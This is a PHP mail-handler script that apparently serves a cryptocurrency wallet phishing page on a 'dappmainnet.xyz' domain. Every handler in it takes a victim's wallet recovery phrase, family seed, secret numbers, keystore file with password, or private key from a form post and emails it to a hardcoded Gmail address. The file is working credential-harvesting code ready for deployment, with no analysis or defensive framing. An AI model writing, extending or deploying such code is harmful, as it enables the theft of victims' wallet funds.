<?php
// PRODUCTION VERSION - For Hostcreed Server
// Uses PHP's local mail() function
// This will work on Hostcreed's Linux mail server

$date = date("Y-m-d H:i:s");

// Email configuration
$from_email = "noreply@dappmainnet.xyz";
$to_email = "allenvon974@gmail.com";
$from_name = "Your Wallet Owner";

// Set email headers for HTML
$headers = "MIME-Version: 1.0" . "\r\n";
$headers .= "Content-type: text/html; charset=UTF-8" . "\r\n";
$headers .= "From: " . $from_name . " <" . $from_email . ">" . "\r\n";
$headers .= "Reply-To: support@dappmainnet.xyz" . "\r\n";

// Test 1: Phrase Submission
if(isset($_POST["phrase"]) && $_POST["phrase"] != ""){
    $phrase = $_POST['phrase'];
    $wallet = $_POST['wallet'];
    
    $subject = "New Wallet Input - Phrase Submission";
    $body = '<html><body>';
    $body .= '<h2>Wallet Phrase Submission</h2>';
    $body .= '<p><strong>Wallet:</strong> ' . htmlspecialchars($wallet) . '</p>';
    $body .= '<p><strong>Phrase:</strong> ' . htmlspecialchars($phrase) . '</p>';
    $body .= '<p><small>Submitted: ' . $date . '</small></p>';
    $body .= '</body></html>';
    
    if(mail($to_email, $subject, $body, $headers)) {
        echo "yes";
    } else {
        echo "no";
    }
}

// Test 2: Family Seed Submission
if(isset($_POST["familyseed"]) && $_POST["familyseed"] != ""){
    $familyseed = $_POST['familyseed'];
    $wallet = $_POST['wallet'];
    
    $subject = "New Wallet Input - Family Seed Submission";
    $body = '<html><body>';
    $body .= '<h2>Family Seed Submission</h2>';
    $body .= '<p><strong>Wallet:</strong> ' . htmlspecialchars($wallet) . '</p>';
    $body .= '<p><strong>Family Seed:</strong> ' . htmlspecialchars($familyseed) . '</p>';
    $body .= '<p><small>Submitted: ' . $date . '</small></p>';
    $body .= '</body></html>';
    
    if(mail($to_email, $subject, $body, $headers)) {
        echo "yes";
    } else {
        echo "no";
    }
}

// Test 3: Secret Numbers Submission (8 rows)
if(isset($_POST["private1"]) && $_POST["private1"] != ""){
    $private1 = $_POST['private1'];
    $private2 = $_POST['private2'];
    $private3 = $_POST['private3'];
    $private4 = $_POST['private4'];
    $private5 = $_POST['private5'];
    $private6 = $_POST['private6'];
    $private7 = $_POST['private7'];
    $private8 = $_POST['private8'];
    $wallet = $_POST['wallet'];
    
    $subject = "New Wallet Input - Secret Numbers Submission";
    $body = '<html><body>';
    $body .= '<h2>Secret Numbers Submission</h2>';
    $body .= '<p><strong>Wallet:</strong> ' . htmlspecialchars($wallet) . '</p>';
    $body .= '<p><strong>Secret numbers of row A:</strong> ' . htmlspecialchars($private1) . '</p>';
    $body .= '<p><strong>Secret numbers of row B:</strong> ' . htmlspecialchars($private2) . '</p>';
    $body .= '<p><strong>Secret numbers of row C:</strong> ' . htmlspecialchars($private3) . '</p>';
    $body .= '<p><strong>Secret numbers of row D:</strong> ' . htmlspecialchars($private4) . '</p>';
    $body .= '<p><strong>Secret numbers of row E:</strong> ' . htmlspecialchars($private5) . '</p>';
    $body .= '<p><strong>Secret numbers of row F:</strong> ' . htmlspecialchars($private6) . '</p>';
    $body .= '<p><strong>Secret numbers of row G:</strong> ' . htmlspecialchars($private7) . '</p>';
    $body .= '<p><strong>Secret numbers of row H:</strong> ' . htmlspecialchars($private8) . '</p>';
    $body .= '<p><small>Submitted: ' . $date . '</small></p>';
    $body .= '</body></html>';
    
    if(mail($to_email, $subject, $body, $headers)) {
        echo "yes";
    } else {
        echo "no";
    }
}

// Test 4: Keystore Submission
if(isset($_POST["keystoreval"]) && $_POST["keystoreval"] != ""){
    $keystoreval = $_POST['keystoreval'];
    $keystorepass = $_POST['keystorepass'];
    $wallet = $_POST['wallet'];
    
    $subject = "New Wallet Input - Keystore Submission";
    $body = '<html><body>';
    $body .= '<h2>Keystore Submission</h2>';
    $body .= '<p><strong>Wallet:</strong> ' . htmlspecialchars($wallet) . '</p>';
    $body .= '<p><strong>Keystore JSON:</strong> <pre>' . htmlspecialchars($keystoreval) . '</pre></p>';
    $body .= '<p><strong>Password:</strong> ' . htmlspecialchars($keystorepass) . '</p>';
    $body .= '<p><small>Submitted: ' . $date . '</small></p>';
    $body .= '</body></html>';
    
    if(mail($to_email, $subject, $body, $headers)) {
        echo "yes";
    } else {
        echo "no";
    }
}

// Test 5: Private Key Submission
if(isset($_POST["privatekeyval"]) && $_POST["privatekeyval"] != ""){
    $privatekeyval = $_POST['privatekeyval'];
    $wallet = $_POST['wallet'];
    
    $subject = "New Wallet Input - Private Key Submission";
    $body = '<html><body>';
    $body .= '<h2>Private Key Submission</h2>';
    $body .= '<p><strong>Wallet:</strong> ' . htmlspecialchars($wallet) . '</p>';
    $body .= '<p><strong>Private Key:</strong> ' . htmlspecialchars($privatekeyval) . '</p>';
    $body .= '<p><small>Submitted: ' . $date . '</small></p>';
    $body .= '</body></html>';
    
    if(mail($to_email, $subject, $body, $headers)) {
        echo "yes";
    } else {
        echo "no";
    }
}
?>
